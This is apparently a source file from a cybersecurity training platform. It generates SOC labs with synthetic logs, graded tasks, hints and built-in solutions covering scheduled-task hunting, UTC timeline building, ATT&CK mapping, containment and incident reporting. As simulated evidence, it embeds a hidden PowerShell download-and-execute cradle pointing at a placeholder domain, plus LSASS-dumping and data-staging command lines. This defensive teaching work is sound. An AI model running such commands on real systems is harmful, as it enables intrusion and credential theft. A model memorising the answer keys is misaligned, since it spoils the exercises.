    const legit = [['GoogleUpdateTaskMachineUA', '"C:\\Program Files (x86)\\Google\\Update\\GoogleUpdate.exe" /ua /installsource scheduler'], ['OneDrive Standalone Update Task', '"C:\\Program Files\\Microsoft OneDrive\\OneDriveStandaloneUpdater.exe"'], ['Adobe Acrobat Update Task', '"C:\\Program Files (x86)\\Common Files\\Adobe\\ARM\\1.0\\AdobeARM.exe"'], ['MicrosoftEdgeUpdateTaskMachineCore', '"C:\\Program Files (x86)\\Microsoft\\EdgeUpdate\\MicrosoftEdgeUpdate.exe" /c']];
    for (const n of names) for (const [tn, act] of legit) if (rng.next() < 0.8) soc.add('wineventlog', start + rng.int(0, 70 * H), { host: n, EventCode: 4698, user: 'SYSTEM', task_name: tn, action: act, message: 'A scheduled task was created' });
    const rogue = rng.pick(['WindowsUpdateCheck', 'MicrosoftEdgeUpdateCore', 'SystemHealthMonitor', 'OneDriveSync']);
    const hostsHit = rng.shuffle(names).slice(0, hard(mode) ? 3 : 2);
    const want = hostsHit.map((n, i) => Number(soc.add('wineventlog', start + rng.int(40, 60) * H + i * 37 * M, { host: n, EventCode: 4698, user: soc.users[i], task_name: rogue, action: `powershell.exe -w hidden -nop -c "IEX (New-Object Net.WebClient).DownloadString('hxxps://${rng.pick(BAD_DOMAINS)}/s')"`, message: 'A scheduled task was created' }).eid));
    for (const n of names) soc.add('wineventlog', start + rng.int(0, 70 * H), { host: n, EventCode: 7045, user: 'SYSTEM', service_name: 'Sophos Endpoint Defense', image: 'C:\\Program Files\\Sophos\\Endpoint Defense\\SEDService.exe', message: 'A service was installed in the system' });
    logonNoise(soc, names.map((n, i) => ({ name: n, ip: soc.ip(`e${i}`) })), start, 70 * H, 80);
    soc.finalize();
    dirAt(soc.ws.sys!, '/home/student/hunts', 0o755, 'student', 'student');
    const tasks: Task[] = [
      { id: 'saved', text: 'Save a search named hunt-schtasks returning exactly the malicious scheduled-task creations.', explain: 'EventCode=4698 + outlier filter.', check: ({ topo }) => savedEvents(topo, 'hunt-schtasks', want) },
      { id: 'doc', text: 'Document the hunt in ~/hunts/hunt-001.md with sections "## Hypothesis", "## Data", "## Query", "## Findings"; Findings name the rogue task and every affected host.', explain: 'Markdown headings.', check: ({ topo }) => {
          const c = fileText(topo, 'ws', '/home/student/hunts/hunt-001.md');
          for (const h of ['Hypothesis', 'Data', 'Query', 'Findings']) if (!new RegExp(`^##\\s+${h}`, 'mi').test(c)) return failR(`Section "## ${h}" is missing.`);
          const f = c.split(/^##\s+Findings/im)[1] ?? '';
          if (!f.includes(rogue)) return failR('Findings do not name the rogue task.');
          const miss = hostsHit.filter((h) => !f.toUpperCase().includes(h));
          return miss.length ? failR(`Findings miss host(s): ${miss.join(', ')}.`) : pass('Hunt documented.');
        } },
      { id: 'q1', text: 'Answer: the rogue task name.', explain: 'Imitates a Windows/vendor name.', check: ({ answers }) => answerEq(answers, 'q1', rogue, 'Task') },
      { id: 'q2', text: 'Answer: the ATT&CK technique ID for scheduled-task persistence.', explain: 'T1053.005.', check: ({ answers }) => answerEq(answers, 'q2', 'T1053.005', 'ID') },
    ];
    const q = `index=wineventlog EventCode=4698 task_name="${rogue}" action=*powershell*`;
    const md = `# Hunt 001 – scheduled task persistence\n\n## Hypothesis\nAn adversary created scheduled tasks that run PowerShell from user context for persistence.\n\n## Data\nWindows Security 4698 (scheduled task created) from all workstations, last 3 days.\n\n## Query\n${q}\n\n## Findings\nConfirmed: task "${rogue}" runs hidden PowerShell downloading a script. Hosts: ${hostsHit.join(', ')}.\n`;
    const cmds = [`siem save hunt-schtasks ${sq(q)}`, `printf '%s' ${sq(md)} > ~/hunts/hunt-001.md`];
    return {
      seed,
      brief: `Hunt mission: "An adversary may have established persistence via scheduled tasks." No alert has fired. Using the wineventlog index (4698 = scheduled task created) across six workstations, baseline the normal tasks, find any malicious ones, save the hunt query and write up the hunt.`,
      summary: rogue,
      topology: soc.t,
      consoleDevices: ['ws'],
      tasks,
      answers: [{ id: 'q1', label: 'Rogue task' }, { id: 'q2', label: 'ATT&CK ID' }],
      examMinutes: 35,
      guided: [
        { title: 'Baseline', device: ANALYST, cmd: "siem search 'index=wineventlog EventCode=4698 | stats count dc(host) as hosts by task_name | sort -count'", body: 'Familiar vendor updaters on most hosts.' },
        { title: 'Outliers', device: ANALYST, cmd: "siem search 'index=wineventlog EventCode=4698 action=*powershell* | table _time host user task_name action'", body: 'PowerShell, hidden window, download cradle.' },
        { title: 'Save', device: ANALYST, cmd: cmds[0], body: 'Exactly the rogue creations.' },
        { title: 'Write up', device: ANALYST, cmd: 'nano ~/hunts/hunt-001.md', body: 'Hypothesis, Data, Query, Findings.' },
      ],
      hints: ['Know normal first.', 'stats … by task_name', 'Wildcards: action=*powershell*', 'Name every affected host in Findings.', `${cmds[0]}\n${md}`],
      solution: `${cmds[0]}\n${md}`,
      solve(t) {
        t = sh(t, 'ws', cmds);
        return { topo: t, answers: { q1: rogue, q2: 'T1053.005' }, events: [] };
      },
    };
  },
};

// ------------------------------------------------------------------ SOC-016
const STORY = ['Phishing link clicked (proxy)', 'Malicious document executed PowerShell (EDR)', 'First C2 connection (firewall)', 'Attacker SSH login to file server (Linux auth)', 'New admin account created (Windows)', 'Large upload to external storage (firewall)', 'Event log cleared (Windows)'];
export const SOC016: FunctionalLab = {
  meta: labById('SOC-016')!,
  canonicalSeed: 716016,
  concept: `Evidence arrives in many time formats and zones. Normalise EVERYTHING to UTC before ordering:
  2026-11-18T17:20:03Z                 ISO 8601 UTC (Z)
  2026-11-18 09:14:07 -0800            local time with offset → add 8 h
  18/Nov/2026:18:25:00 +0100           web server (CLF) → subtract 1 h
  Nov 18 12:31:15 (host TZ America/New_York, EST = UTC-5) syslog has no year/zone – take them from the host
  11/18/2026 9:40:22 AM (PST, UTC-8)   Windows/US format, 12-hour clock
  1795540822                           Unix epoch seconds (date -u -d @N)
Then sort, identify the first malicious event (initial access) and the sequence. Watch for clock skew between sources.`,
  takeaways: ['Convert every timestamp to UTC first.', 'Syslog lacks year and zone – document assumptions.', 'The earliest malicious event is your initial access.'],
  related: ['SOC-008', 'SOC-019', 'SOC-017'],
  generate(seed, mode) {
    const rng = createRng(seed);
    const soc = socEnv(rng, { endpoints: ['WKS-01'] });
    const n = hard(mode) ? 7 : 6;
    let t = DAY + rng.int(14, 18) * H + rng.int(0, 59) * M + rng.int(0, 59) * 1000;
    const times: number[] = [];
    for (let i = 0; i < n; i++) {
      times.push(t);
      t += rng.int(3, 40) * M + rng.int(0, 59) * 1000;
    }
    const fmts = rng.shuffle(['iso', 'offset', 'clf', 'syslog', 'win', 'epoch', 'ist']).slice(0, n);
    const p2 = (x: number) => String(x).padStart(2, '0');
    const parts = (ms: number) => {
      const d = new Date(ms);
      return { Y: d.getUTCFullYear(), Mo: d.getUTCMonth(), D: d.getUTCDate(), h: d.getUTCHours(), m: d.getUTCMinutes(), s: d.getUTCSeconds() };
    };
    const fmt = (f: string, ms: number) => {
      if (f === 'iso') return `${iso(ms)}`;
      if (f === 'epoch') return `${Math.floor(ms / 1000)} (Unix epoch seconds)`;
      if (f === 'offset') {
        const p = parts(ms - 8 * H);
        return `${p.Y}-${p2(p.Mo + 1)}-${p2(p.D)} ${p2(p.h)}:${p2(p.m)}:${p2(p.s)} -0800`;
      }
      if (f === 'clf') {
        const p = parts(ms + 1 * H);
        return `${p2(p.D)}/${MONS[p.Mo]}/${p.Y}:${p2(p.h)}:${p2(p.m)}:${p2(p.s)} +0100`;
      }
      if (f === 'syslog') {
        const p = parts(ms - 5 * H);
        return `${MONS[p.Mo]} ${String(p.D).padStart(2, ' ')} ${p2(p.h)}:${p2(p.m)}:${p2(p.s)}  (syslog; host timezone America/New_York, EST UTC-5)`;
      }
      if (f === 'ist') {
        const p = parts(ms + 5.5 * H);
        return `${p.Y}-${p2(p.Mo + 1)}-${p2(p.D)}T${p2(p.h)}:${p2(p.m)}:${p2(p.s)}+05:30`;
      }
      const p = parts(ms - 8 * H);
      const h12 = p.h % 12 === 0 ? 12 : p.h % 12;
      return `${p.Mo + 1}/${p.D}/${p.Y} ${h12}:${p2(p.m)}:${p2(p.s)} ${p.h < 12 ? 'AM' : 'PM'}  (Windows, PST UTC-8)`;
    };
    const labels = 'ABCDEFG'.split('').slice(0, n);
    const order = rng.shuffle(labels.map((_, i) => i));
    const ev = labels.map((l, k) => ({ l, i: order[k] }));
    const lines = ev.map(({ l, i }) => `${l}. ${STORY[i]}\n   timestamp: ${fmt(fmts[i], times[i])}`);
    fileAt(soc.ws.sys!, '/home/student/cases/evidence.txt', `Evidence collected for case IR-2026-118 (labels are in collection order, NOT time order)\n\n${lines.join('\n\n')}\n`, 0o644, 'student', 'student');
    soc.finalize();
    const sorted = ev.slice().sort((a, b) => times[a.i] - times[b.i]);
    const first = sorted[0].l;
    const tasks: Task[] = [
      { id: 'tl', text: 'Write ~/cases/timeline.csv: one line per evidence item "UTC ISO time,label" (e.g. 2026-11-18T17:14:07Z,C), sorted oldest first.', explain: 'Normalise, then sort.', check: ({ topo }) => {
          const rows = fileText(topo, 'ws', '/home/student/cases/timeline.csv').split('\n').map((l) => l.split(',').map((x) => x.trim())).filter((r) => /^\d{4}-/.test(r[0] ?? ''));
          if (rows.length !== n) return failR(`timeline.csv has ${rows.length} dated rows; there are ${n} evidence items.`);
          for (const { l, i } of ev) {
            const r = rows.find((x) => x[1]?.toUpperCase() === l);
            if (!r) return failR(`Item ${l} is missing.`);
            if (Date.parse(r[0]) !== times[i]) return failR(`Item ${l}: ${r[0]} is not the correct UTC time.`);
          }
          for (let k = 1; k < rows.length; k++) if (Date.parse(rows[k][0]) < Date.parse(rows[k - 1][0])) return failR('Rows are not sorted oldest first.');
          return pass('Timeline normalised and ordered.');
        } },
      { id: 'q1', text: 'Answer: the label of the initial-access event (earliest).', explain: 'First in UTC.', check: ({ answers }) => answerEq(answers, 'q1', first, 'Label') },
      { id: 'q2', text: 'Answer: minutes between the first and the last event (rounded down).', explain: 'Subtract UTC times.', check: ({ answers }) => answerEq(answers, 'q2', Math.floor((times[n - 1] - times[0]) / M), 'Minutes') },
    ];
    const csv = sorted.map(({ l, i }) => `${iso(times[i])},${l}`);
    const cmds = [`printf '%s\\n' ${csv.map(sq).join(' ')} > ~/cases/timeline.csv`];
    return {
      seed,
      brief: `Evidence for case IR-2026-118 was collected from ${n} sources, each with its own timestamp format and time zone (~/cases/evidence.txt). Normalise every timestamp to UTC, put the items in order and write ~/cases/timeline.csv. Identify the initial-access event.`,
      summary: `first ${first}`,
      topology: soc.t,
      consoleDevices: ['ws'],
      tasks,
      answers: [{ id: 'q1', label: 'Initial-access label' }, { id: 'q2', label: 'Minutes first → last' }],
      examMinutes: 30,
      guided: [
        { title: 'Read', device: ANALYST, cmd: 'cat ~/cases/evidence.txt', body: 'Note each format and offset.' },
        { title: 'Convert', device: ANALYST, cmd: "date -u -d '2026-11-18 09:14:07 -0800' +%Y-%m-%dT%H:%M:%SZ", body: 'date understands offsets; epoch: date -u -d @N. Or convert by hand.' },
        { title: 'Write', device: ANALYST, cmd: 'nano ~/cases/timeline.csv', body: 'UTC ISO,label – then sort.' },
      ],
      hints: ['UTC = local − offset.', '-0800 → add 8 h; +0100 → subtract 1 h; +05:30 → subtract 5 h 30.', 'EST is UTC-5; 12 PM is noon.', 'sort ~/cases/timeline.csv works on ISO strings.', csv.join('\n')],
      solution: csv.join('\n'),
      solve(t) {
        t = sh(t, 'ws', cmds);
        return { topo: t, answers: { q1: first, q2: String(Math.floor((times[n - 1] - times[0]) / M)) }, events: [] };
      },
    };
  },
};
const MONS = ['Jan', 'Feb', 'Mar', 'Apr', 'May', 'Jun', 'Jul', 'Aug', 'Sep', 'Oct', 'Nov', 'Dec'];

// ------------------------------------------------------------------ SOC-017
const TECH: [string, string, string, string][] = [
  ['T1566.001', 'Spearphishing Attachment', 'Initial Access', 'User opened a macro-enabled .docm attachment from an external sender'],
  ['T1566.002', 'Spearphishing Link', 'Initial Access', 'User clicked a link in an e-mail leading to a fake login page'],
  ['T1110.003', 'Password Spraying', 'Credential Access', 'One source tried one password against 40 accounts'],
  ['T1078', 'Valid Accounts', 'Defense Evasion / Persistence / Initial Access', 'Attacker logged in to the VPN with a stolen employee password'],
  ['T1059.001', 'PowerShell', 'Execution', 'powershell.exe -nop -w hidden -enc … spawned by an Office application'],
  ['T1053.005', 'Scheduled Task', 'Persistence', 'A new scheduled task runs a script from C:\\Users\\Public at logon'],
  ['T1136.002', 'Create Account: Domain Account', 'Persistence', 'A new domain user was created at 02:13 by a help-desk account'],
  ['T1003.001', 'OS Credential Dumping: LSASS Memory', 'Credential Access', 'procdump.exe -ma lsass.exe was executed'],
  ['T1021.001', 'Remote Services: RDP', 'Lateral Movement', 'Attacker moved to a server with mstsc / logon type 10'],
  ['T1021.002', 'Remote Services: SMB/Windows Admin Shares', 'Lateral Movement', 'A service binary was copied to \\\\SRV\\ADMIN$ and started remotely'],
  ['T1046', 'Network Service Discovery', 'Discovery', 'An internal workstation probed 1,000 ports on 50 hosts'],
  ['T1071.001', 'Application Layer Protocol: Web Protocols', 'Command and Control', 'Implant beacons over HTTPS every 60 seconds'],
  ['T1071.004', 'Application Layer Protocol: DNS', 'Command and Control', 'Commands and data are carried in TXT queries to long random subdomains'],
  ['T1567.002', 'Exfiltration to Cloud Storage', 'Exfiltration', '2 GB uploaded to a cloud storage provider at 03:00'],
  ['T1562.001', 'Impair Defenses: Disable or Modify Tools', 'Defense Evasion', 'Defender real-time protection was turned off via PowerShell'],
  ['T1070.001', 'Indicator Removal: Clear Windows Event Logs', 'Defense Evasion', 'Security event log cleared (event 1102)'],
  ['T1486', 'Data Encrypted for Impact', 'Impact', 'Files across shares renamed with a .lockd extension and a ransom note dropped'],
  ['T1218.011', 'System Binary Proxy Execution: Rundll32', 'Defense Evasion', 'rundll32.exe loaded a DLL from %TEMP% and connected to the internet'],
];
export const SOC017: FunctionalLab = {
  meta: labById('SOC-017')!,
  canonicalSeed: 717017,
  concept: `MITRE ATT&CK is a knowledge base of adversary behaviour: TACTICS (the why – Initial Access, Execution, Persistence, Privilege Escalation, Defense Evasion, Credential Access, Discovery, Lateral Movement, Collection, Command and Control, Exfiltration, Impact) and TECHNIQUES/sub-techniques (the how – T1059.001 PowerShell).
Mapping observations to techniques gives a common language, shows the attack's progression, and reveals DETECTION GAPS: behaviours that happened but raised no alert. ATT&CK Navigator colours techniques you detect vs observed; gaps become detection-engineering backlog.
Map the most specific sub-technique the evidence supports (T1566.001 attachment vs T1566.002 link).`,
  takeaways: ['Tactic = goal, technique = method.', 'Use the most specific sub-technique supported by evidence.', 'Observed-but-undetected = detection gap.'],
  related: ['SOC-015', 'SOC-016', 'SOC-019'],
  generate(seed, mode) {
    const rng = createRng(seed);
    const soc = socEnv(rng, { endpoints: ['WKS-01'] });
    const pick = rng.shuffle(TECH).slice(0, hard(mode) ? 10 : 7);
    const gap = rng.int(0, pick.length - 1);
    const obs = pick.map((x, i) => `O${i + 1}: ${x[3]}  [detected by: ${i === gap ? 'none' : rng.pick(['EDR rule', 'SIEM correlation', 'firewall alert', 'mail gateway'])}]`);
    const s = soc.ws.sys!;
    fileAt(s, '/home/student/cases/observations.txt', `Observed behaviours – case IR-2026-121\n\n${obs.join('\n')}\n`, 0o644, 'student', 'student');
    dirAt(s, '/home/student/attack', 0o755, 'student', 'student');
    fileAt(s, '/home/student/attack/techniques.txt', `MITRE ATT&CK (Enterprise) – local reference excerpt (training)\nID          TACTIC                          NAME\n${rng.shuffle(TECH).map((x) => `${x[0].padEnd(11)} ${x[2].padEnd(31)} ${x[1]}`).join('\n')}\n`, 0o644, 'student', 'student');
    soc.finalize();
    const ti = rng.int(0, pick.length - 1);
    const tasks: Task[] = [
      { id: 'map', text: 'Write ~/cases/attack-map.csv with lines observation,technique_id (e.g. O1,T1059.001) for every observation.', explain: 'Most specific sub-technique.', check: ({ topo }) => {
          const rows = Object.fromEntries(fileText(topo, 'ws', '/home/student/cases/attack-map.csv').split('\n').map((l) => l.split(',').map((x) => x.trim().toUpperCase())).filter((r) => /^O\d+$/.test(r[0] ?? '')).map((r) => [r[0], r[1]]));
          for (let i = 0; i < pick.length; i++) {
            const got = rows[`O${i + 1}`];
            if (!got) return failR(`O${i + 1} is not mapped.`);
            if (got !== pick[i][0]) return failR(`O${i + 1}: ${got} is not the best match.`);
          }
          return pass('All observations mapped.');
        } },
      { id: 'q1', text: `Answer: the tactic of O${ti + 1}.`, explain: 'From the reference.', check: ({ answers }) => ((answers.q1 ?? '').trim().toLowerCase() && pick[ti][2].toLowerCase().split(' / ').includes((answers.q1 ?? '').trim().toLowerCase()) ? pass('Correct tactic.') : failR('Tactic: check the reference table.')) },
      { id: 'q2', text: 'Answer: which observation is a detection gap?', explain: 'detected by: none.', check: ({ answers }) => answerEq(answers, 'q2', `O${gap + 1}`, 'Observation') },
    ];
    const csv = ['observation,technique_id', ...pick.map((x, i) => `O${i + 1},${x[0]}`)];
    const cmds = [`printf '%s\\n' ${csv.map(sq).join(' ')} > ~/cases/attack-map.csv`];
    return {
      seed,
      brief: `Map the behaviours observed in case IR-2026-121 (~/cases/observations.txt) to MITRE ATT&CK techniques using the local reference (~/attack/techniques.txt). Record the mapping and identify the detection gap.`,
      summary: pick.map((x) => x[0]).join(' '),
      topology: soc.t,
      consoleDevices: ['ws'],
      tasks,
      answers: [{ id: 'q1', label: `Tactic of O${ti + 1}` }, { id: 'q2', label: 'Detection gap (O#)' }],
      examMinutes: 25,
      guided: [
        { title: 'Observations', device: ANALYST, cmd: 'cat ~/cases/observations.txt', body: 'What happened, and what detected it.' },
        { title: 'Reference', device: ANALYST, cmd: "grep -i 'phish\\|powershell\\|scheduled' ~/attack/techniques.txt", body: 'Find the closest technique.' },
        { title: 'Map', device: ANALYST, cmd: 'nano ~/cases/attack-map.csv', body: 'O#,T####(.###)' },
      ],
      hints: ['One technique per observation.', 'grep the reference by keyword.', 'Attachment vs link; HTTPS vs DNS C2.', 'Gap = detected by: none.', csv.join('\n')],
      solution: csv.join('\n'),
      solve(t) {
        t = sh(t, 'ws', cmds);
        return { topo: t, answers: { q1: pick[ti][2].split(' / ')[0], q2: `O${gap + 1}` }, events: [] };
      },
    };
  },
};

// ------------------------------------------------------------------ shared incident for 018–020
function incident(soc: Soc, o: { user: string; ep: number; c2id: string; c2dom: string; start: number }) {
  const { rng } = soc;
  const host = `WKS-0${o.ep + 1}`;
  const hip = soc.ip(`e${o.ep}`);
  const c2 = byIp(soc.t, o.c2id);
  const t0 = o.start;
  const mail = soc.add('email', t0, { host: 'MAIL-GW', from: `billing@${rng.pick(['invoice-portal.test', 'secure-docs-share.test'])}`, to: `${o.user}@corp.example`, subject: 'Overdue invoice – action required', attachment: 'Invoice_2211.docm', action: 'delivered', spf: 'softfail', dkim: 'none' });
  const ch = edrChain(soc, host, o.user, t0 + 14 * M, o.c2dom);
  const beacons: number[] = [];
  for (let i = 0; i < 40; i++) beacons.push(soc.add('proxy', t0 + 15 * M + i * 60_000, { host: 'PROXY', src: hip, user: o.user, domain: o.c2dom, dest: c2, url: `https://${o.c2dom}/api/v2/sync`, method: 'POST', status: 200, bytes_out: 514, bytes_in: 130, category: 'uncategorized' })._time);
  const ssh = soc.add('linux', t0 + 52 * M, { host: 'FILE-SRV', src: hip, user: o.user, action: 'accepted', method: 'password', message: `Accepted password for ${o.user} from ${hip} port 50412 ssh2` });
  const archive = soc.add('linux', t0 + 61 * M, { host: 'FILE-SRV', user: o.user, action: 'sudo', message: `sudo: ${o.user} : COMMAND=/usr/bin/tar czf /tmp/.f.tgz /srv/finance` });
  soc.alert({ id: 'AL-7001', time: ch.events[2]._time + 60_000, rule: 'EDR: Office spawned encoded PowerShell', severity: 'high', host, user: o.user, summary: 'winword.exe → cmd.exe → powershell -enc' });
  return { host, hip, c2, ch, mail, ssh, archive, firstBeacon: beacons[0] };
}

// ------------------------------------------------------------------ SOC-018
export const SOC018: FunctionalLab = {
  meta: labById('SOC-018')!,
  canonicalSeed: 718018,
  concept: `Containment stops the damage while preserving evidence and business operations (NIST SP 800-61: preparation → detection & analysis → CONTAINMENT, eradication & recovery → post-incident).
Typical short-term containment:
• Isolate compromised endpoints (EDR network containment keeps memory/disk for forensics – better than powering off).
• Block attacker infrastructure (C2 IPs/domains) at the egress firewall/proxy/DNS.
• Disable or lock compromised accounts, revoke sessions/tokens, rotate credentials.
Balance business impact: do NOT isolate critical servers that are not compromised (e.g. a production database) – contain around them instead. Verify containment: the attacker paths fail, business paths still work. Record every action.`,
  takeaways: ['Isolate, block, disable – then verify.', 'Contain only what is compromised; protect critical services.', 'Verification covers both attacker and business paths.'],
  related: ['SOC-012', 'SOC-019', 'SEC-020'],
  generate(seed, mode) {
    const rng = createRng(seed);
    const c2dom = rng.pick(BAD_DOMAINS);
    const soc = socEnv(rng, { endpoints: ['WKS-01', 'WKS-02', 'WKS-03'], servers: [{ name: 'FILE-SRV', id: 'file' }, { name: 'DB-SRV', id: 'db', services: [['postgresql', 5432]] }, { name: 'APP-SRV', id: 'app', services: [['webapp', 8080]] }], internet: [{ name: 'INET-C2', id: 'c2', services: [['https', 443]] }, { name: 'INET-WEB', id: 'web', services: [['https', 443]] }] });
    const ep = rng.int(0, 2);
    const user = soc.users[ep];
    const fs = sysIn(soc.t, 'file');
    addUser(fs, user, { pw: 'set' });
    addUser(fs, 'opsadmin', { pw: 'set' });
    syncAccountFiles(fs);
    const start = DAY + rng.int(8, 12) * H;
    proxyNoise(soc, [0, 1, 2].map((i) => ({ ip: soc.ip(`e${i}`), user: soc.users[i] })), start - 4 * H, 8 * H, 120);
    const inc = incident(soc, { user, ep, c2id: 'c2', c2dom, start });
    soc.finalize();
    const other = (ep + 1) % 3;
    const tasks: Task[] = [
      { id: 'iso', text: `Isolate the compromised workstation with EDR. Do not isolate any server or healthy workstation.`, explain: 'edr isolate HOST', check: ({ topo }) => {
          if (!isolated(topo, `e${ep}`)) return failR(`${inc.host} is not isolated.`);
          const wrong = ['file', 'db', 'app', ...[0, 1, 2].filter((i) => i !== ep).map((i) => `e${i}`)].filter((id) => isolated(topo, id));
          return wrong.length ? failR(`Isolated without cause: ${wrong.map((id) => topo.devices.find((d) => d.id === id)!.hostname).join(', ')}.`) : pass(`${inc.host} isolated.`);
        } },
      { id: 'c2', text: 'Block the C2 address at EDGE-FW for every internal host; normal web keeps working.', explain: 'iptables FORWARD -d C2 -j DROP', check: ({ topo }) => {
          if (reach(topo, `e${other}`, inc.c2, 443)) return failR('Internal hosts can still reach the C2 on 443.');
          if (!reach(topo, `e${other}`, byIp(topo, 'web'), 443)) return failR('Normal web access is broken.');
          return pass('C2 blocked.');
        } },
      { id: 'acct', text: `Lock the compromised account on FILE-SRV (it was used for SSH). opsadmin must remain usable.`, explain: 'sudo usermod -L USER', check: ({ topo }) => {
          const s = sysIn(topo, 'file');
          if (userByName(s, user)?.pw !== 'locked') return failR('The compromised account is not locked on FILE-SRV.');
          return userByName(s, 'opsadmin')?.pw === 'locked' ? failR('opsadmin was locked without cause.') : pass('Account locked.');
        } },
      { id: 'biz', text: 'Business services still work: APP-SRV reaches DB-SRV on 5432 and users reach APP-SRV on 8080.', explain: 'Verify the business path.', check: ({ topo }) => (reach(topo, 'app', soc.ip('db'), 5432) && reach(topo, `e${other}`, soc.ip('app'), 8080) ? pass('Business paths intact.') : failR('A business path (APP-SRV → DB-SRV:5432 or users → APP-SRV:8080) is broken.')) },
      { id: 'q1', text: 'Answer: why not simply isolate DB-SRV "to be safe"?', explain: 'Impact vs evidence.', check: ({ answers }) => pickAnswer(answers, 'q1', 'It is not compromised and isolating it would stop a critical business service') },
      ...(hard(mode) ? [{ id: 'q2', text: 'Answer: which NIST incident-response phase comes after containment?', explain: '800-61.', check: ({ answers }: { answers: Record<string, string> }) => pickAnswer(answers, 'q2', 'Eradication and recovery') }] : []),
    ];
    const cmds = [`edr isolate ${inc.host}`];
    const fwCmds = [`sudo iptables -I FORWARD -d ${inc.c2} -j DROP`];
    const fsCmds = [`sudo usermod -L ${user}`];
    return {
      seed,
      brief: `Incident in progress (AL-7001). The SIEM shows a phishing document executed on a workstation, which now beacons to C2, and the same user's credentials were used to SSH into FILE-SRV. DB-SRV and APP-SRV run the order system and must stay up. Investigate just enough to scope it (indexes email, edr, proxy, linux), then CONTAIN: isolate the endpoint, block the C2, lock the account on FILE-SRV – and verify.`,
      summary: `${inc.host} / ${user}`,
      topology: soc.t,
      consoleDevices: ['ws', 'fw', 'file'],
      tasks,
      answers: [{ id: 'q1', label: 'Why not isolate DB-SRV?', options: ['It is not compromised and isolating it would stop a critical business service', 'EDR cannot isolate servers', 'Databases cannot be infected', 'It is faster to reboot it'] }, ...(hard(mode) ? [{ id: 'q2', label: 'Phase after containment', options: ['Eradication and recovery', 'Preparation', 'Detection and analysis', 'Lessons learned only'] }] : [])],
      examMinutes: 35,
      guided: [
        { title: 'Scope', device: ANALYST, cmd: 'siem alert AL-7001 ; edr alerts', body: 'Which host, which user?' },
        { title: 'C2', device: ANALYST, cmd: `siem search 'index=proxy user=${user} | stats count by domain dest'`, body: 'The beacon destination.' },
        { title: 'Lateral', device: ANALYST, cmd: "siem search 'index=linux | table _time host user src message'", body: 'SSH to FILE-SRV with the same account.' },
        { title: 'Contain', device: ANALYST, cmd: cmds[0], body: `Then EDGE-FW: ${fwCmds[0]} ; FILE-SRV: ${fsCmds[0]}` },
      ],
      hints: ['Endpoint, infrastructure, identity.', 'edr isolate / iptables FORWARD / usermod -L', 'Only the compromised workstation.', 'Test business paths after each step.', `SOC-WS: ${cmds[0]}\nEDGE-FW: ${fwCmds[0]}\nFILE-SRV: ${fsCmds[0]}`],
      solution: `SOC-WS: ${cmds[0]}\nEDGE-FW: ${fwCmds[0]}\nFILE-SRV: ${fsCmds[0]}`,
      solve(t) {
        t = sh(t, 'ws', cmds);
        t = sh(t, 'fw', fwCmds);
        t = sh(t, 'file', fsCmds);
        return { topo: t, answers: { q1: 'It is not compromised and isolating it would stop a critical business service', ...(hard(mode) ? { q2: 'Eradication and recovery' } : {}) }, events: [] };
      },
    };
  },
};

// ------------------------------------------------------------------ SOC-019
const SECTIONS = ['Executive Summary', 'Timeline', 'Impact', 'Root Cause', 'Recommendations'];
function reportCheck(text: string, facts: { label: string; any: string[] }[], times: number[], minTimes: number, extra: string[] = []) {
  for (const h of [...SECTIONS, ...extra]) if (!new RegExp(`^#+\\s*${h}`, 'mi').test(text)) return failR(`Section "${h}" is missing (use a Markdown heading).`);
  const plain = refang(text).toLowerCase();
  for (const f of facts) if (!f.any.some((a) => plain.includes(a.toLowerCase()))) return failR(`The report does not mention the ${f.label}.`);
  const tl = (text.split(/^#+\s*Timeline/im)[1] ?? '').split(/^#+\s/m)[0];
  const hits = times.filter((t) => tl.includes(iso(t).slice(0, 16)));
  if (hits.length < minTimes) return failR(`The Timeline section has ${hits.length} of the key events with correct UTC times (to the minute); at least ${minTimes} needed.`);
  const rec = (text.split(/^#+\s*Recommendations/im)[1] ?? '').split(/^#+\s/m)[0];
  if (rec.split('\n').filter((l) => /^\s*([-*]|\d+\.)\s+\S/.test(l)).length < 3) return failR('Recommendations need at least three list items.');
  return pass('Report complete and evidence-based.');
}
export const SOC019: FunctionalLab = {
  meta: labById('SOC-019')!,
  canonicalSeed: 719019,
  concept: `An incident report serves two audiences:
• Executive summary (top, ½ page, no jargon): what happened, business impact, whether it is contained, what decisions/funding are needed.
• Technical body: Timeline (UTC, evidence-backed), Impact/scope (hosts, accounts, data), Root cause (initial access vector and the control that failed), Indicators (defanged), Actions taken, Recommendations (specific, prioritised, owned).
Write facts, not guesses – mark assumptions. Every claim should trace to evidence (event time, log source). Recommendations address the root cause (e.g. block macros from the internet, MFA, EDR rule), not just the symptom.`,
  takeaways: ['Executive summary first, in plain language.', 'Timeline in UTC with evidence.', 'Recommendations fix the root cause and are specific.'],
  related: ['SOC-016', 'SOC-018', 'SOC-020'],
  generate(seed, mode) {
    const rng = createRng(seed);
    const c2dom = rng.pick(BAD_DOMAINS);
    const soc = socEnv(rng, { endpoints: ['WKS-01', 'WKS-02', 'WKS-03'], servers: [{ name: 'FILE-SRV', id: 'file' }], internet: [{ name: 'INET-C2', id: 'c2', services: [['https', 443]] }] });
    const ep = rng.int(0, 2);
    const user = soc.users[ep];
    const start = DAY + rng.int(8, 12) * H;
    proxyNoise(soc, [0, 1, 2].map((i) => ({ ip: soc.ip(`e${i}`), user: soc.users[i] })), start - 4 * H, 8 * H, 100);
    const inc = incident(soc, { user, ep, c2id: 'c2', c2dom, start });
    const num = rng.int(100, 999);
    fileAt(soc.ws.sys!, '/home/student/cases/case-notes.txt', `Case IR-2026-${num} – analyst notes\n- Alert AL-7001 on ${inc.host} (user ${user}).\n- Containment done by the night shift: host isolated, C2 blocked, account locked.\n- Finance share on FILE-SRV was archived by the attacker; transfer not confirmed.\n- TODO: write the incident report (~/reports/IR-2026-${num}.md).\n`, 0o644, 'student', 'student');
    dirAt(soc.ws.sys!, '/home/student/reports', 0o755, 'student', 'student');
    soc.finalize();
    const path = `/home/student/reports/IR-2026-${num}.md`;
    const facts = [{ label: 'compromised workstation', any: [inc.host] }, { label: 'compromised account', any: [user] }, { label: 'C2 domain', any: [c2dom] }, { label: 'initial access vector (phishing attachment)', any: ['phishing', 'phish'] }, { label: 'file server touched by the attacker', any: ['FILE-SRV'] }];
    const times = [inc.mail._time, inc.ch.events[0]._time, inc.ch.events[2]._time, inc.firstBeacon, inc.ssh._time, inc.archive._time];
    const tasks: Task[] = [
